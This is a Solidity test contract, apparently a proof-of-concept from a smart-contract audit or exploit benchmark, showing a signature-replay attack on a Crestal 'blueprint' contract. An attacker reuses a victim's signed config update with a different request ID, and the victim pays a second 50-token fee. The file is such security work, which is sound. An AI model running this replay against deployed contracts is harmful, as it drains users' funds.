// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L05_r1 is ExhibitHarness {
    address victim;
    address attacker;
    uint256 victimPk = 0xA11CE;
    bytes32 pid1;
    bytes32 pid2;
    bytes32 reqA;
    bytes32 reqB;
    string constant CFG = "config1";
    string constant URL = "app.crestal.network";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        pid1 = keccak256("pid1");
        pid2 = keccak256("pid2");

        vm.prank(victim);
        reqA = blueprint.createAgentWithToken(pid1, "prop", address(0), "url", address(mockToken));
        vm.prank(victim);
        reqB = blueprint.createAgentWithToken(pid2, "prop", address(0), "url", address(mockToken));

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid1, reqA);
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid2, reqB);
    }

    function exploit() internal override {
        victim = vm.addr(victimPk);
        attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid1, CFG, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 balBefore = mockToken.balanceOf(victim);
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid1, reqA, CFG, sig);
        uint256 balAfterFirst = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfterFirst, 50e18, "first charge");

        // Attacker replays the same signature but substitutes requestID reqB
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid1, reqB, CFG, sig);
        uint256 balAfterReplay = mockToken.balanceOf(victim);
        assertEq(balAfterFirst - balAfterReplay, 50e18, "replay charged victim again");
    }
}
